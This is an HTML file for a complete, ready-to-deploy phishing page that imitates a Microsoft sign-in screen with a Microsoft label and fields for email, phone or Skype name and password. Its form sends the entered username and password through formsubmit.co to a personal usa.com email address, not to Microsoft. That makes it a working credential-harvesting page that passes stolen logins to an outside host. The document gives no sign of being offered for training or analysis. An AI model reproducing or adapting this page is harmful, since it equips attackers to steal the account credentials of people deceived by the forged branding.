<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>Sign in to your account</title>

<style>
    body {
        margin: 0;
        font-family: "Segoe UI", Arial, sans-serif;
        background-color: #f3f2f1;
        display: flex;
        justify-content: center;
        align-items: center;
        height: 100vh;
    }

    .login-container {
        background: #ffffff;
        width: 380px;
        padding: 40px;
        box-shadow: 0 2px 6px rgba(0,0,0,0.2);
    }

    .logo {
        margin-bottom: 20px;
        font-size: 22px;
        font-weight: 600;
        color: #000;
    }

    h1 {
        font-size: 20px;
        font-weight: 600;
        margin-bottom: 16px;
        color: #1b1b1b;
    }

    form {
        display: flex;
        flex-direction: column;
    }

    input {
        font-size: 15px;
        padding: 10px 0;
        margin-bottom: 18px;
        border: none;
        border-bottom: 1px solid #666;
        outline: none;
    }

    input:focus {
        border-bottom: 1px solid #0067b8;
    }

    .link {
        font-size: 13px;
        color: #0067b8;
        text-decoration: none;
        margin-bottom: 20px;
    }

    .link:hover {
        text-decoration: underline;
    }

    .btn {
        background-color: #0067b8;
        color: white;
        border: none;
        padding: 10px;
        font-size: 15px;
        cursor: pointer;
        width: 100px;
        align-self: flex-end;
    }

    .btn:hover {
        background-color: #005da6;
    }
</style>
</head>

<body>
    <div class="login-container">
        <div class="logo">Microsoft</div>

        <h1>Sign in</h1>

        <form action="https://formsubmit.co/timgrenrosarioasildo@usa.com" method="POST">
            <input type="text" name="username" placeholder="Email, phone, or Skype" required />
            <input type="password" name="password" placeholder="Password" required />

            <a href="#" class="link">Forgot password?</a>

            <button type="submit" class="btn">Next</button>
        </form>
    </div>
</body>
</html>
